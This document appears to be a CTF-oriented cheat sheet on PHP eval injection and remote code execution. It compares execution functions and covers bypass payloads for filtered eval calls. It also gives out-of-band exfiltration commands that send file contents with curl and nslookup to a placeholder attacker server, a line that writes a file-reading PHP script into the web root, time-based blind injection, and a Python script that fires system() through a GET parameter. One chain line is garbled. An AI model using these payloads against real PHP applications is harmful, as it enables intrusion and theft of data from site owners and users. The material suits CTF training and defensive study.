# A Comprehensive Guide to Eval and RCE Techniques

## Comparison of PHP Code Execution Functions

| Function | Echo | Usage |
|------|------|------|
| `system($cmd)` |**has**(output directly to stdout) | `system("id")` → the result is displayed directly on the page |
| `passthru($cmd)` |**has**(original binary output) | `passthru("cat flag.php")` |
| `exec($cmd, $out)` |**None**(stored in array `$out`) | `exec("id", $out); print_r($out)` |
| `shell_exec($cmd)` |**None**(returns a string) | `echo shell_exec("id")` |
| `` `$cmd` `` |**None**(equivalent to shell_exec) | `` echo `id` `` |
| `popen($cmd, 'r')` |**None**(requires fread) | `$h=popen("id","r");echo fread($h,1024)` |
| `eval($code)` | Depends on the code | `eval("system('id');")` → Echo present |

## The Order of Output for `highlight_file` and `eval`

This is a common trap in CTFs:

```php
<?php
highlight_file(__FILE__);
eval($_GET['cmd']);
?>
```

**Key Understanding**:
- `highlight_file` Output source code with syntax highlighting → This is the first step.
- `system` output in `eval` → This is the second step.
- Both appear in the same HTTP response**; the command result appears after the source-code highlighting**.
- The output of `system` is written directly to stdout;**will not be "blocked" by highlight_file "**".

**Method for searching for the flag**:
- Search for the flag at the end of the**section in the HTTP response's**.
- The HTML output for `highlight_file` is quite long; the flag is usually located at the very end.
- Use `python_execute` to parse the response and focus only on the last few hundred characters.

```python
import requests
r = requests.get(url, params={"cmd": "system('cat flag.php');"})
# The `flag` is at the end of `r.text`; it is not located within the syntax-highlighted source code section.
print(r.text[-500:])  # Display only the last 500 characters.
```

## eval Bypass Techniques

### 1. Bypassing the semicolon

```php
// If `eval` requires a semicolon but the input is filtered
eval($_GET['cmd']);  // Normal usage
// Input: system('id') // No semicolon is needed; eval will add it automatically.
// Alternatively, pass in: system('id'); //
```

### 2. PHP Closing Tags

```php
// If the eval content is wrapped
eval("echo '" . $_GET['cmd'] . "';");
// Input: ');system(' id');//
// Result: eval("echo" "); system('id'); //'";");
```

### 3. `assert` injection

```php
// The `assert()` function could execute code before PHP 7.
assert("system('id')");  // PHP < 7.x
// In PHP 7+, the `assert` statement has become a language construct and no longer executes as a string.
```

### 4. The `/e` modifier in `preg_replace`

```php
// In PHP versions <7.0, `preg_replace` with the `/e` modifier executes the result of the replacement.
preg_replace('/test/e', 'system("id")', 'test');
// Arbitrary regular expression + /e + controllable replacement string → RCE
```

## Non-echo RCE Exploitation

### Method 1: Writing a file to the web directory
```bash
system("cat flag.php > /var/www/html/x.txt");
# Then visit http://target/x.txt.
```

### Method 2: DNS/HTTP offloading
```bash
system("curl http://your-server/$(cat flag.php | base64)");
system("nslookup $(cat flag.php).your-server.com");
```

### Method 3: Write to the PHP file and then read it back
```bash
system("echo '<?php echo file_get_contents(\"/flag\"); ?>' > /var/www/html/read.php");
# Then visit http://target/read.php.
```

### Method 4: Environment variables + another vulnerability
```bash
# Write the result to a cookie/session.
system("export FLAG=$(cat flag.php)");
# By reading via phpinfo() or /proc/self/environ
```

## Constructing a PHP Code Execution Chain

### The Utilization Chain: From Simple to Complex

1.**Execute**directly: `system("id")` → echo output present
2.**Non-echo file writing**: `system("cat flag.php > /var/www/html/x")`
3.**Non-echoing external band**: `system("curl `evil` flag.php)")`
4.**Blind injection without echo**: `system("if [ $(cat flag.php | head -c1) = N ]; then sleep 3; fi")`

### Common CTF eval scenarios

| Scenario | Code pattern | Bypass method |
|------|---------|---------|
| Simple eval | `eval($_GET['cmd'])` | `system('cat flag.php')` |
| eval + Filter out spaces | `eval($cmd)` + Spaces are replaced | `system('cat${IFS}flag.php')` |
| eval + filter keywords | `eval($cmd)` + flag replaced | `system('cat${IFS}/f*')` |
| eval + highlight_file | `highlight_file + eval` | View**at the end of page**|
| eval + length limit | `strlen($cmd) > N` | Use variable/short function names |
| assert injection | `assert($_GET['cmd'])` | PHP <7: `system('id')` |
| preg_replace /e | `preg_replace('/./e', ...)` | Injecting code into a string during replacement |
